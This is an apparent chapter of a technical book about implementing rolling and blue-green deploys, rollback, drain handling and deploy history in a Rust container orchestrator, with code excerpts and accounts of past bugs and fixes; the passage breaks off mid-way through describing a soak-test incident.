# Ship It

Up to now, deploying a new version of an app meant stopping the old one and starting the new one. If the new version was broken, users saw errors. If you had three replicas, all three went down at once. That's not how production works.

This chapter adds rolling deploys: replace instances one at a time, health-check each new instance before moving on, and automatically revert if anything goes wrong.

Reliaburger is meant to be batteries-included. In a Kubernetes world you'd reach for a Deployment controller, maybe Argo Rollouts, maybe a service mesh to handle the traffic shifting. That's three add-ons and a lot of YAML to do one thing: swap a running version for a new one without dropping requests. We want that in the box. So the whole machinery lives in one subsystem, `meat`, alongside the scheduler that already knows where instances run.

## Why deploys need a state machine

A deploy is not a single action. It's a sequence of coordinated steps, each of which can succeed, fail, or time out. The system needs to know exactly where it is in that sequence at all times, especially if the leader node crashes halfway through and a new leader has to pick up where it left off.

Picture the alternative. You write a function that starts the new version, waits, flips the routing, and stops the old one — top to bottom, no explicit state. It works on your laptop. Then in production the leader crashes between "flip routing" and "stop old version". The new leader has no idea what the old one was doing. Did the routing flip happen? Are there now two versions both serving traffic, or none? You can't tell, because the progress lived in a stack frame that died with the process.

The fix is to make the progress data, not control flow. Write down the current phase, commit it somewhere durable, and let any node read it back and continue. That's a state machine: an enum with a `transition` method that takes an event and produces the next state, or rejects the transition. The enum is the written-down progress; Raft (from Chapter 2) is the durable somewhere.

We also rejected shelling out to an external tool. A deploy needs to know the cluster's current placements, talk to the health checker, and rewrite the ingress routing table: all things the agent already has in-process. Spawning `kubectl`-equivalent would mean re-plumbing all of that across a process boundary. Keeping it in `meat` is both simpler and faster.

## The deploy state machine

```rust
enum DeployPhase {
    Pending,
    RunningPreDeps,
    Rolling,
    Halted,
    Reverting,
    RolledBack,
    Completed,
    Failed,
    Cancelled,
}
```

Nine states. Every valid transition is a `match` arm. Every invalid transition returns an error. The compiler forces you to handle every case. You can't accidentally forget what happens when a step fails during the reverting phase — the compiler won't let you.

The happy path is simple: `Pending → Rolling → Completed`. Start the deploy, replace instances one by one, done.

The interesting paths are the failure ones. If a health check fails during rolling:
- With `auto_rollback = true`: `Rolling → Reverting → RolledBack` (revert all upgraded instances)
- With `auto_rollback = false`: `Rolling → Halted` (stop and let the operator decide)

If a pre-deploy dependency job fails: `RunningPreDeps → Failed` (no instances were touched, nothing to revert).

## Configuring a deploy

Before any of that runs, we turn the user's config into a `DeployConfig`. The app's TOML can set a few knobs — how long to wait for health, how long to drain, whether to auto-rollback — and anything it leaves out falls back to a sensible default:

```rust
impl Default for DeployConfig {
    fn default() -> Self {
        Self {
            strategy: DeployStrategy::Rolling,
            max_surge: 1,
            max_unavailable: 0,
            drain_timeout: Duration::from_secs(30),
            health_timeout: Duration::from_secs(60),
            auto_rollback: true,
            max_failed_probes: None,
        }
    }
}
```

`Default` is a trait the standard library defines, and `#[derive(Default)]` or a hand-written `impl` gives a type its "empty" value. Python has no real equivalent — you'd scatter `None` defaults across a constructor's keyword arguments. Go has zero values, but you can't change what they are; a `bool` is always `false` by default. Here we say plainly: a deploy with nothing specified rolls one instance at a time, waits 60 seconds for health, and rolls back on failure.

Merging the user's overrides on top of those defaults shows off a Rust feature that landed recently, the *let-chain*:

```rust
pub fn from_spec(spec: &crate::config::app::DeploySpec) -> Self {
    let mut cfg = Self::default();
    if let Some(ref s) = spec.strategy
        && s == "blue-green"
    {
        cfg.strategy = DeployStrategy::BlueGreen;
    }
    if let Some(ref s) = spec.drain_timeout
        && let Some(d) = parse_duration(s)
    {
        cfg.drain_timeout = d;
    }
    // ... the rest of the fields, same shape ...
    cfg
}
```

Read `if let Some(ref s) = spec.strategy && s == "blue-green"` as: "if the strategy field is set (it's an `Option`, so it might be absent), bind its contents to `s`, *and* if `s` equals the string, then run the block." Both conditions in one `if`. Before let-chains you'd have nested two `if`s or written a `match`, drifting rightward with every optional field. A C programmer reads this like `if (spec->strategy && strcmp(s, "blue-green") == 0)`, except the compiler guarantees you can't touch `s` unless the value was actually present. There's no null to dereference.

`parse_duration` is a small helper that turns `"30s"` or `"5m"` into a `Duration`. It returns `Option<Duration>` rather than erroring, so a malformed string simply leaves the default in place — the second half of the let-chain (`&& let Some(d) = parse_duration(s)`) only assigns when parsing succeeds.

The minutes and hours branches multiply, and the November 2026 audit caught them multiplying carelessly (#2480):

```rust
} else if let Some(mins) = s.strip_suffix('m') {
    mins.parse::<u64>()
        .ok()
        .and_then(|m| m.checked_mul(60))
        .map(Duration::from_secs)
```

The first version said `m * 60`. Rust checks integer overflow in debug and test builds and panics; a release build (unless `overflow-checks` is on in the profile, and ours isn't) wraps around like C. So `"307445734561825861m"` panicked in a test and became 44 seconds in production, a value that then passed validation. `checked_mul` returns `Option<u64>`, `None` on overflow, and `and_then` threads that `None` through, so an unrepresentable duration is refused like any other bad string. When you want the arithmetic to fail rather than clamp, `checked_*` is the family to reach for; `saturating_*` (below) is for when the limit is a fine answer.

## The rolling sequence

Each instance replacement follows five sub-steps:

1. **Start** the new instance (same node, new image)
2. **Health check** — wait for the health probe to pass (up to `health_timeout`)
3. **Routing update** — add the new instance to the load balancer, remove the old one
4. **Drain** — wait for in-flight requests to the old instance to finish (up to `drain_timeout`)
5. **Stop** — kill the old instance

If the health check fails at step 2, we stop the new instance and don't touch the old one. The old instance is still serving traffic. Nothing broke. That's the whole point.

## The rolling planner

Which of those steps comes next? On a three-replica app with `max_surge = 1`, the answer changes as the rollout goes: start a replacement, retire an old instance, start another. The agent asks one pure function, `plan_rolling_step` in `src/meat/deploy_types.rs`, every time round its loop:

```rust
pub fn plan_rolling_step(
    target: u32,
    new_healthy: u32,
    new_pending: u32,
    old_remaining: u32,
    max_surge: u32,
    max_unavailable: u32,
) -> RollingStep {
    if new_healthy >= target && old_remaining == 0 {
        return RollingStep::Done;
    }

    let serving = new_healthy + old_remaining;
    let total = new_healthy + new_pending + old_remaining;

    // Start a replacement when one is still owed and surge allows it.
    let owed = new_healthy + new_pending < target;
    if owed && total < target.saturating_add(max_surge) {
        return RollingStep::StartNew;
    }

    // Otherwise retire an old instance, provided serving stays within the
    // unavailable budget.
    if old_remaining > 0 && serving > target.saturating_sub(max_unavailable) {
        return RollingStep::RetireOld;
    }
    // ... Wait while replacements come up, Stuck if neither move is allowed
}
```

The two bounds are the whole decision. `max_surge` caps how far *above* the target the total may go, so it decides whether another replacement may start. `max_unavailable` caps how far *below* the target the serving count may fall, so it decides whether an old instance may retire. `saturating_add` and `saturating_sub` stop at the numeric limits instead of overflowing, which matters for `u32`: `0 - 1` would panic in a debug build and wrap to four billion in a release one.

`RollingStep` is a five-variant enum (`StartNew`, `RetireOld`, `Wait`, `Done`, `Stuck`), and the agent `match`es on it, so the compiler makes sure every answer is handled. `Stuck` is only reachable with both bounds at zero, which `DeployConfig::validate` refuses. It exists to fail loudly rather than spin.

Why a pure function? Because every combination is a one-line unit test, with no runtime, no containers and no clock. `default_surge_keeps_one_spare_and_never_dips`, `zero_surge_replaces_in_place` and `full_surge_matches_the_old_all_at_once_behaviour` each walk a whole rollout through the planner and check the serving count never drops below the floor.

### What we tried first: a driver trait

The first version of this chapter had a different shape. A `DeployOrchestrator` drove the steps through a `DeployDriver` trait, with a `MockDriver` for tests and a production driver to come. It was a tidy design: the orchestrator was generic over the driver, so tests ran the same deploy logic against the mock in microseconds.

The production driver never came. Every method on the trait was a plain synchronous `fn`, and the agent is `async` top to bottom: starting a container, waiting on a health probe and draining connections are all `.await` points. A synchronous trait can't `.await`, and bridging the two (blocking on a runtime handle inside an async task) is exactly the kind of thing that deadlocks under load. So the agent grew its own hand-rolled rollout against the async runtime, and the orchestrator stayed behind as a model that only tests ever ran. Two implementations of the same rules can drift apart without anyone noticing, and these did: the model knew about `max_surge` long before the agent honoured it.

In August 2026 we deleted the orchestrator, the trait, the mock and the model's blue-green path, about 800 lines. What survived is what the agent could actually use: the pure planner above, and the agent's own deploy worker, tested against a fake container runtime instead of a fake driver. The lesson isn't "traits are bad". It's that an abstraction has to fit the runtime it serves, and a trait with one real implementation that never arrives is a model, not an interface.

## Automatic rollback

When a replacement fails its health check, the deploy worker calls `abort_rollout`. With `auto_rollback = false` it stops there, keeps the healthy replacements, and records the deploy as `Halted`, so the operator decides. With `auto_rollback = true` (the default), what happens depends on how far the rollout got. If no old instance has retired yet, the abort tears the replacements down and the old fleet carries on as if nothing happened. If some have, it rolls *backwards*: it starts previous-spec instances to make up the capacity, through the same planner, before it retires a healthy replacement. If the previous spec won't start either, the deploy ends `Halted` with the reason.

That second case took us a while to get right: see "A rollback must not cost capacity" at the end of the chapter.

## Dependency ordering

Jobs can declare `run_before = ["app.web"]`, meaning they must complete before the rolling phase begins. Database migrations are the classic example: you want `migrate` to finish before `web` gets the new code.

The gate is the app spec in Raft. Once that spec commits, any node can start the new version, so the migration has to finish first. Apply records a deployment intent (`JobApplyCommit`), admits the prerequisite hooks as runs of the common job lifecycle, and waits for their accepted results. A migration opens the gate only after a positive zero exit. Then one Raft entry publishes the apps and admits the ordinary jobs together, and registers each cron schedule as a durable definition whose UTC minutes the leader claims itself. Prerequisites must reference an app in the same apply and effective namespace. A failed hook fails the deploy with no instance touched, and an unknown outcome never opens the gate: someone has to look first (see "Jobs that might already have run", below).

Migration cancellation also needs a boundary after the job settles. An accepted cancellation remains meaningful when the child subsequently exits zero: check it after settlement and immediately before proposing the desired-state transaction. A proposal already submitted to Raft can still commit; cancellation cannot roll that transaction back. Each replicated ownership write has a five-second caller deadline. A timeout does not tell us whether Raft committed, so we keep the uncertain fence and report an error. This is why the terminal job watcher ends without inventing a release when its settlement write stalls.

Two of the tests for this were testing something else ([#1058](https://github.com/reliaburger/reliaburger/issues/1058)). Their names promised a hung *commit* and a hung *failed-hook settlement*, but after hanging the council they sent `POST /v1/deploys/operations/{id}/cancel`, so what they really proved was that a stalled cancellation returns a bounded `503`. That's worth keeping, so they now say so: `hung_cancel_after_a_successful_hook_…` and `hung_cancel_after_a_failed_hook_…`. The writes their names promised have no HTTP caller at all. The leader issues them from its own tick: `JobApplyCommit` once every hook has succeeded, `DeployCancel` once one has failed. The new tests seed a deployment with a finished hook, hang every council write, and let the real leader loop run. A test-only hook in `CouncilNode` records each write that hung and when it arrived, so the test can watch the leader try the settlement write, give up on it after its write timeout, and try it again on a later tick. A second attempt is the proof that the stall didn't wedge the leader; a gap of at least the write timeout between the two proves the first was really held, not refused. In production that timeout is `WRITE_TIMEOUT`, 10 seconds. The first version of these tests waited it out for real: each hung settlement write and the tick's hung `CronObserve` cost 10 seconds apiece, so every run spent over 20 seconds against a 40-second bound, close to failing on a loaded runner. The leader's council writes now take their timeout from the `TaskArrayService`, as a standalone publication already did, and the tests give it one second. Each now runs in about two. Meanwhile the durable intent must stay byte-for-byte what it was, no agent may be told to publish, and a failed hook must never even try `JobApplyCommit`. Drop the deadline around either write, or skip the failed-hook branch, and the matching test fails, while the old cancellation tests stay green.

The first version held the gate differently. Raft recorded a bounded *claim* owning every app and job identity in the apply, with the leadership term that admitted it, until the jobs settled. A claim from an earlier term could never be released, each one reserved its jobs' resources on every candidate node, and a few leader changes during leased applies quietly leaked capacity. In 0.2.0 the claims went (#681), along with the agent's own job runner: Chapter 17's "Retiring the batch engine from Chapter 12" tells that story.

## What actually runs

The path that deploys your app lives in the Bun agent, in `src/bun/agent/deploy_worker.rs`: `rolling_redeploy` and `blue_green_redeploy`, each calling the supervisor and the container runtime directly.

- **`run_before`**: the hooks run on the common job lifecycle before the app is published, as "Dependency ordering" describes. The agent itself no longer runs jobs; a deploy that names one is refused before it touches a runtime.
- **Rolling**: `rolling_redeploy` loops on `plan_rolling_step`, starting a replacement or retiring an old instance as the planner says, until it answers `Done`.
- **Blue-green**: `strategy = "blue-green"` dispatches to `blue_green_redeploy`, which brings the whole green fleet up and health-checks it while blue keeps serving, then publishes green and retires blue. A green failure leaves blue untouched. Chapter 9 covers it.
- **Scheduled jobs**: a job with a `schedule = "0 3 * * *"` doesn't run at deploy time at all. It's parsed by a small dependency-free cron matcher (`meat::cron`), and the leader claims each matching UTC minute as one run.

## Raft persistence

The original plan was to commit deploy state to Raft at every phase transition, so that a new leader could read the last known state and resume a half-finished deploy. That's why the phase is an enum we can write down rather than a position in the code: a value survives a process death, a stack frame doesn't.

The wired cluster path ended up keeping no deploy state in Raft at all. Each node rolls its own share, and the leader reads progress from the nodes' reports (more on that at the end of the chapter). What it does keep in Raft is small: the last ten specs of each app that rolled out everywhere, and the spec whose rollout failed.

Finished deploys move into a per-app history on each node, so `relish history` and the API can show what shipped when. We don't keep it forever. An app that deploys fifty times a day, or a bad version the reconciler retries every five minutes, would grow it without bound. `DeployHistory` in `src/bun/agent/deploy_ops.rs` caps it, by app and by number of apps:

```rust
pub struct DeployHistory {
    apps: std::collections::HashMap<crate::meat::types::AppId, AppHistory>,
    /// Writes so far, to tell which app was written longest ago.
    writes: u64,
}

pub(crate) fn record(&mut self, entry: crate::meat::deploy_types::DeployHistoryEntry) {
    self.writes += 1;
    let app = self.apps.entry(entry.app_id.clone()).or_default();
    app.last_write = self.writes;
    app.entries.push_back(entry);
    while app.entries.len() > DEPLOY_HISTORY_PER_APP {
        app.entries.pop_front();
    }
    if self.apps.len() > DEPLOY_HISTORY_APPS
        && let Some(oldest) = self
            .apps
            .iter()
            .min_by_key(|(_, app)| app.last_write)
            .map(|(id, _)| id.clone())
    {
        self.apps.remove(&oldest);
    }
}
```

Each app's entries sit in a `VecDeque`, a ring buffer: `push_back` adds at one end and `pop_front` drops the oldest from the other, both in constant time, where removing the first element of a `Vec` shifts every other one along. `entry(...).or_default()` is the `HashMap` entry API: it finds the app's slot, or inserts an empty `AppHistory` (built by its derived `Default`) and hands back a mutable reference to it either way, with one lookup. `DEPLOY_HISTORY_PER_APP` is fifty and `DEPLOY_HISTORY_APPS` a thousand.

The history used to be one `Vec` for every app, trimmed with `retain` for the app just written (#2428). Every write walked the whole vector twice under the lock that readers share, and nothing ever dropped an app: a node serving a preview environment per pull request kept fifty specs for every name it had seen until Bun restarted. Now a write touches its own app's entries, and the app written longest ago goes when a new one takes the count past a thousand. Only a new app can do that, so the scan of the apps, never of their entries, runs at most once per new app. A retired app keeps its history until then: a node can't tell an app that was deleted from one that moved to another node, and `relish history` merges every node's records, so a moved app's history on its old node is still part of the story.

For a long time there was no cap. The agent's history was a plain `Vec` that every deploy, retry and abort pushed a whole `AppSpec` onto, and nothing ever trimmed it. A bad version that the reconciler retried every five minutes added an entry every five minutes, forever, and a restart threw the lot away, so `relish rollback` answered 404 after an upgrade. Now the history is capped on each node, and the rollback source moved to the council (see the end of the chapter).

Each entry has a `created_at` and a `completed_at`, so you'd expect the gap between them to be how long the deploy took. For months it was always zero. Every writer built the entry the moment the deploy ended, with `created_at: SystemTime::now()` and `completed_at: SystemTime::now()` on consecutive lines. The fields were right; the moment we read the clock for the first one was wrong. Nobody noticed in `relish history`, because a deploy that finished at 14:02:07 looks fine whatever time it says it started. The soak noticed, sort of: its app start p99 was 1 ms in every record from 0.2.4 on ([#1640](https://github.com/reliaburger/reliaburger/issues/1640)). That's not a fast container start, it's two clock reads in a row.

The fix reads the clock once, when the node starts deploying an app, and carries that `SystemTime` down to whichever path writes the entry: the fresh deploy, an in-place share change, an aborted rollout, or the rollout's commit, which runs on the agent loop and gets the start inside its `DeployOp::FinaliseRollingDeploy` message. All four now build the entry with one constructor, `DeployHistoryEntry::finished`, which reads the clock for `completed_at` itself. A caller can't stamp both ends with the same instant any more, because it only supplies one of them.

`run_deploy` already reads an `Instant` at the top, but that one is for the whole batch: a config with three apps deploys them one after another, so the third app's entry would claim the first two apps' time as well. That's why the start is read per app. And why a `SystemTime` and not a second `Instant`? An `Instant` is monotonic, which is what you want for measuring a duration, but it has no meaning outside the process, so you can't serialise it into an API answer. A `SystemTime` is wall-clock time, and that's what the history reports. The duration comes out of two wall-clock reads on the same node, so a clock step during a deploy could skew one entry; NTP slews rather than steps on a healthy node, and we accepted that. `deploy_history_spans_the_time_the_deploy_took` in `src/bun/agent/tests/mod.rs` slows the mock runtime's creates by 300 ms and checks that a fresh deploy, a rolling and a blue-green redeploy, an in-place share change and a rollout that halts after its health wait each record a span at least that long, and no longer than the deploy really took. Both bounds allow 5 ms of slack, because the span comes from the wall clock and the bounds from the monotonic one, and the two can disagree slightly.

## Under the hood: key patterns

### The transition function

The phase enum and its transition function live on in `src/meat/deploy_types.rs`. The agent doesn't drive a `DeployState` through them (it reports each outcome as a `DeployResult`: `Completed`, `RolledBack`, `Halted` or `Failed`), but the table is still the clearest statement of the rules, and its tests pin them. The core is a single `match` on `(current_phase, event)`:

```rust
pub fn transition(&mut self, event: DeployEvent) -> Result<(), DeployError> {
    let new_phase = match (&self.phase, &event) {
        (DeployPhase::Pending, DeployEvent::Start) => {
            if self.request.pre_deploy_jobs.is_empty() {
                DeployPhase::Rolling
            } else {
                DeployPhase::RunningPreDeps
            }
        }
        (DeployPhase::Pending, DeployEvent::Cancel) => DeployPhase::Cancelled,
        (DeployPhase::RunningPreDeps, DeployEvent::PreDepsComplete) => DeployPhase::Rolling,
        (DeployPhase::RunningPreDeps, DeployEvent::PreDepsFailed) => DeployPhase::Failed,
        (DeployPhase::Rolling, DeployEvent::StepFailed(_)) => {
            if self.request.config.auto_rollback {
                DeployPhase::Reverting
            } else {
                DeployPhase::Halted
            }
        }
        // ... more arms ...
        _ => {
            return Err(DeployError::InvalidTransition {
                from: self.phase,
                event,
            });
        }
    };

    self.phase = new_phase;
    self.phase_changed_at = SystemTime::now();
    Ok(())
}
```

The wildcard `_` catches every `(phase, event)` combination not explicitly listed. In Go or Java, that would be a `default:` case that's easy to forget. In Rust, the compiler enforces exhaustiveness. Add a tenth state and every `match` that doesn't handle it becomes a compile error.

The conditional logic within arms (checking `pre_deploy_jobs.is_empty()`, `config.auto_rollback`) keeps the state machine compact. Each arm is a function from (state, event, context) to next state. No separate transition table, no matrix to maintain.

### The rollout loop

`plan_rolling_step` only says what to do. `rolling_redeploy` does it, and feeds the result back in on the next pass. Stripped of its error handling, the loop looks like this:

```rust
loop {
    if self.report_cancellation(events).await {
        new_failed = true;
        break;
    }
    let step = crate::meat::deploy_types::plan_rolling_step(
        replica_count,
        started.healthy.len() as u32,
        0, // the start path health-waits inline, so nothing is ever pending here
        (existing.len() - retired) as u32,
        deploy_config.max_surge,
        deploy_config.max_unavailable,
    );
    match step {
        RollingStep::Done | RollingStep::Wait => break,
        RollingStep::Stuck => { /* report and fail */ }
        RollingStep::RetireOld => {
            let old_id = existing[retired].clone();
            if let Err(error) = self
                .retire_old_instance(&old_id, deploy_config.drain_timeout)
                .await
            {
                // keep the started replacements for cleanup, report, stop
            }
            retired += 1;
            continue;
        }
        RollingStep::StartNew => {}
    }
    // start the next ordinal's replacement and wait for its health check
}
```

The shape is: ask the planner, act, count what changed, ask again. The planner knows the *rules*; the loop knows the *actions*. That split is what lets the rules be tested without any I/O, while the loop is tested against a fake runtime.

The five sub-steps are spread over three functions. `start_replacement` starts the new instance (1), waits for its health probe (2) and publishes it as a backend so routing picks it up (3). `retire_old_instance` drains the old one (4) and stops it (5). Every retirement waits for its replacement to be serving first, unless `max_unavailable` lets the old one go early or a managed volume forces stop-first (two processes must never write the same directory).

### `relish deploy`, `history`, and `rollback`

The CLI is a thin client over the agent's HTTP API. On a single node, `relish deploy` streams the agent's progress lines to your terminal as the rollout goes ("starting new instance", "healthy ✓", "stopping old instance") and ends with a one-line summary, `deploy started: N instance(s): …`. On a cluster it can't: the API returns as soon as the council has recorded the spec, and each node rolls its share later, so you get one line and watch the rest with `relish status`. `relish history <app>` prints the sliding window of past deploys. And `relish lint` validates an app's config, including the deploy section, before you ship it.

That last claim used to be half true. `strategy` was a free string, and anything but `"blue-green"` meant rolling, so `"bluegreen"` rolled without a word. A `drain_timeout` of `"1m30s"` or `"500ms"` failed to parse and quietly became the 30-second default. Neither reached `relish lint`. Now `strategy` deserialises into the `DeployStrategy` enum, with `#[serde(rename_all = "kebab-case")]` mapping `BlueGreen` to `"blue-green"`, so an unknown value fails to parse at all; and `DeployConfig::parse` refuses a duration that doesn't parse, the same "refuse, don't clamp" rule `[autoscale]` follows. `unknown_deploy_strategy_is_rejected` and `unparseable_drain_timeout_is_rejected` pin both.

A duration that parses can still be absurd. The deploy worker turns `health_timeout` into a deadline with `Instant::now() + wait`, and `impl Add<Duration> for Instant` panics when the sum doesn't fit, which a value like `"9223372036854775807s"` guarantees. The panic killed that app's deploy worker part-way through a rollout, with the replacement running beside the old instances and no rollback (#2378). `DeployConfig::parse` now caps both timeouts, at a day for `health_timeout` (the same bound as `[health] initial_delay`) and an hour for `drain_timeout` (the same as `stop_grace`), and names the cap when it refuses one. `an_over_long_deploy_timeout_is_refused` pins it. The general lesson for C and Go readers: `Instant + Duration` is checked arithmetic that panics; `Instant::checked_add` is the form that hands you an `Option` instead.

`relish rollback <app>` deserves its own paragraph, because for a long time it was a lie. The command read the last successful entry from history and *printed* the image name, followed by "(use `relish apply` with the previous config to rollback)". It rolled nothing back; it told you to. Worse, it couldn't have worked even if it tried: the deploy history stored the image string but not the *spec*, so there was nothing to re-apply. And the fresh-deploy path — the very first deploy of an app — recorded no history at all, so a two-deploy app only had one entry.

The fix threads through the whole path. Deploy history entries now carry the full `AppSpec` (`Option<Box<AppSpec>>`, defaulted so old entries still deserialise), every deploy path records one including the first, and `POST /v1/rollback/{app}/{namespace}` finds the last-but-one successful spec and redeploys it through the same machinery as `apply` — Raft in cluster mode, a local deploy otherwise. "Last-but-one" matters: the newest successful entry is the version you're running *now*, so rollback targets the one before it. With no previous version, you get a clean 404, not a redeploy of the current one.

This is a small feature with a sharp lesson: a command that describes an action instead of performing it is worse than no command, because it looks done. `relish rollback` had a help string, a history lookup, and formatted output — everything except the rollback.

"Last-but-one" was right on one node and wrong on a cluster, in three ways. The handler read only the history of the node you asked, which may never have run the app. Every node records its own rollout, so once history merged across the cluster (F07), the last-but-one entry was usually another node's copy of the *current* deploy. And a node records the spec it deployed, whose `replicas` is that node's share. Re-applying it as the app's spec would roll a three-replica app back to one replica. `rollback_target` now reads the merged history, treats the spec in Raft as the current version, compares specs with the replica count set aside (which collapses the per-node copies), and returns the newest one that differs, at the current scale. `rollback_skips_other_nodes_copies_of_the_current_version` and `rollback_keeps_the_apps_replica_count` pin both halves.

### Failure injection with `MockGrill`

The deploy worker's tests run the real worker against `MockGrill` (`src/grill/mock.rs`), a fake container runtime that implements the same `Grill` trait as runc. Setters inject the failures a test needs: `set_fail_create`, `set_fail_stop`, `set_ignore_kill`, `set_call_delay`. Health failures come from a tiny HTTP responder the test spawns, answering `500` to make a replacement fail its probe:

```rust
async fn rolling_redeploy_rolls_back_when_the_probe_fails() {
    let port = spawn_health_responder(500).await;
    let (mut agent, tx, shutdown, grill) = test_agent_with_grill();
    // ...
    let events = send_deploy(&tx, health_gated_config(port, "rolling")).await;
    // the error event names the failed probe, and the old instance still runs
}
```

The setters take `&self`, not `&mut self`, because the test and the agent both hold the mock. Inside, it keeps its state behind `Arc<Mutex<…>>`, so a test can change a failure mode while the agent is mid-deploy. That's *interior mutability*: mutation through a shared reference, with the borrow check moved from compile time to the lock.

## Wiring drain, surge and rollback into the live path

For a long time the deploy model was the honest part and the live Bun agent was the shortcut. When you redeployed a running app, the agent started the new instances, then reached straight for `kill` on the old ones. No drain. In-flight HTTP and WebSocket traffic got the rug pulled out from under it mid-request. The `DrainTracker` we built in the Wrapper existed, had tests, and was wired to nothing.

Two problems, then, and both are about the gap between "we told it to stop" and "it actually stopped".

### The drain tracker reaches the real proxy

The Wrapper proxy and the Bun agent are separate tasks. They already share one thing: the routing table, behind an `Arc<RwLock<RoutingTable>>`. When the agent rebuilds routes after a deploy, the proxy sees the new table on its next request. We give them a second shared thing — the drain tracker:

```rust
#[derive(Clone)]
pub struct SharedDrains(Arc<Mutex<DrainTracker>>);
```

`Arc<Mutex<T>>` is Rust's way of sharing something mutable between tasks. The `Arc` (atomically reference-counted pointer) hands out cheap clones that all point at the same tracker; the `Mutex` makes sure only one task mutates it at a time. We reach for the *tokio* `Mutex`, not the one in `std`, because a tokio mutex yields the task while it waits for the lock instead of blocking the whole runtime thread. Blocking a runtime thread on a lock is the kind of thing that wedges an async system under load.

The agent owns a `SharedDrains` and hands a clone to the proxy when it binds the ingress listeners. Now the two sides can cooperate. When a request arrives for a backend that's draining, the proxy bumps that instance's in-flight count, and drops it again when the response finishes:

```rust
let _drain_guard = match &state.drains {
    Some(drains) if drains.is_draining(&instance_id).await => {
        drains.increment_connections(&instance_id).await;
        Some(DrainGuard { drains: drains.clone(), instance_id })
    }
    _ => None,
};
```

`DrainGuard` is a small RAII type — hold it for the request's lifetime, and its `Drop` releases the count on *every* exit path, including the error returns and the early `502`s. Rust runs `Drop` deterministically when a value leaves scope, so there's no way to forget the decrement. There's one wrinkle: `Drop` can't be `async`, and our decrement is. So the guard's `Drop` spawns a tiny task to do the async release. It runs promptly; the count comes back down.

### Retire means drain, then wait for exit

With the proxy reporting in-flight traffic, the agent's retire path can finally do the right thing:

```rust
async fn drain_and_stop_instance<G: Grill>(
    drains: &SharedDrains,
    grill: &G,
    id: &InstanceId,
    drain_timeout: Duration,
) {
    drains.start_drain(&drain_command(id, drain_timeout)).await;
    drains.wait_drained(&id.0).await;
    // stop, poll until Stopped, kill if the grace elapses
}
```

Before this runs, the deploy publishes the *new* backends and rebuilds the routing table. So by the time we start draining, the proxy is already sending new requests to the fresh instances. The old ones only have to wait out the requests they were already handling. `wait_drained` polls until the instance's in-flight count hits zero or its deadline passes — new traffic already goes elsewhere, so this is a countdown, not a losing battle.

Notice what this function *takes*: a drain handle and a grill, both cloneable, and no `&self`. That's deliberate, and it's the second half of a lesson that took two rounds to learn. Our first version was a method on the agent, called from the finaliser — which runs on the agent's command loop. The command loop is the single owner of all agent state; while one command executes, every other command waits. A drain is a wait of up to `drain_timeout` *per instance*, and a blue-green cut-over retires the whole old fleet at once. Do that arithmetic on the loop and a routine redeploy of a three-replica app freezes health checks, status queries and cluster RPC for up to ninety seconds. The fix is a division of labour: the spawned deploy worker owns every wait (it calls this free function per instance), and the loop gets only fast bookkeeping messages — "this one's drained and stopped, forget it". The cut-over ordering is preserved by doing it in three steps: publish the green backends (fast, on the loop), drain and stop blue (slow, on the worker), then tear down the old bookkeeping (fast, on the loop). A test pins the ordering by holding a connection open on blue and asserting green is routable — and the agent still answers commands — mid-drain.

This is where `max_unavailable` becomes real rather than aspirational. The rolling path brings a new replica up and healthy *before* it retires an old one, so the count of serving instances never dips below the target: while the old ones drain, the new ones are already taking traffic.

Read that back with `max_surge` in mind, though, and something's missing. "Bring every new replica up, then retire the old ones" satisfies `max_unavailable = 0` beautifully. It also completely ignores `max_surge`. On a three-replica app it means six containers at peak, whatever you configured — and the default is `max_surge = 1`, which asks for four.

So one of the two knobs was load-bearing and the other was decoration. `max_surge` parsed, validated, appeared in the config docs, and changed nothing. That's a worse failure than not supporting it at all: an operator who sets `max_surge = 1` because the node hasn't the headroom for double has been told their constraint is respected, and it isn't.

The two bounds are really one small decision, repeated:

```rust
pub fn plan_rolling_step(
    target: u32,
    new_healthy: u32,
    new_pending: u32,
    old_remaining: u32,
    max_surge: u32,
    max_unavailable: u32,
) -> RollingStep {
    if new_healthy >= target && old_remaining == 0 {
        return RollingStep::Done;
    }
    let serving = new_healthy + old_remaining;
    let total = new_healthy + new_pending + old_remaining;

    let owed = new_healthy + new_pending < target;
    if owed && total < target.saturating_add(max_surge) {
        return RollingStep::StartNew;
    }
    if old_remaining > 0 && serving > target.saturating_sub(max_unavailable) {
        return RollingStep::RetireOld;
    }
    // …
}
```

`max_surge` gates starting (how far above the target may `total` go?), `max_unavailable` gates retiring (how far below may `serving` fall?). Ask that question repeatedly and the rollout walks itself: with the defaults it starts one, retires one, starts one, retires one. With `max_surge = 0, max_unavailable = 1` it retires *first* and never exceeds the target, which is what you want when there's no spare capacity at all.

Two things fell out of writing it this way.

The first is that `max_surge = 0` and `max_unavailable = 0` together are unsatisfiable. You may not go above the target, so you can't start a replacement; you may not go below it, so you can't retire anything. Nothing in the config validated that pair, so it would have produced a rollout that looked live and made no progress. The planner returns a distinct `Stuck` for it and `DeployConfig::validate` rejects it at apply time with an explanation. When you write a rule as an explicit predicate, its unsatisfiable cases tend to walk up and introduce themselves; buried in a loop they'd have stayed hidden until someone hit one.

The second is a hazard the interleaving created. Retiring old instances *during* the rollout rather than all at the end means the command loop gets a turn between retirements — and a deliberately stopped instance still sitting in `supervisor.instances` looks exactly like a crashed one to the restart driver, which would helpfully bring it back. So retirement drops the instance from the supervisor in the same turn that stops it (`Supervisor::retire_instance`). Interleaving two loops that used to run one-after-the-other is a reliable way to discover which of your invariants were really just orderings.

Testing this is where the pure planner pays off. The unit tests don't assert step sequences — that would pin the implementation — they replay a whole rollout and assert the *envelope*: peak total and minimum serving. A proptest then does the same for every combination of target, existing count and bounds that validation permits. And because a planner nothing calls is worse than no planner (this codebase has a long history of exactly that), there are agent-level tests that replay the grill's call log to count live containers: three replicas with `max_surge = 1` peak at four, and they peak at six against the old code.

### One volume, one writer

Surge-first is the right default for a web server. For an app with a managed volume it's quietly wrong, and the V02 soak found out how.

The soak's writer is a shell loop on a managed volume: append the next number to `/data/seq`, `sync`, log `ACK n`. It started on node 2, and then the harness cut node 2's power in the middle of an upgrade walk. The node came back, the old binary started the writer again, and four seconds later the upgrade replaced the binary before its placement reconciler could record that deploy as applied. The new binary adopted the running writer, found the placement still pending and deployed it again. The app already had an instance, so that deploy was a rolling redeploy with the default `max_surge = 1`: start `soak-writer-g1-0`, wait for it, then retire `soak-writer-0`.

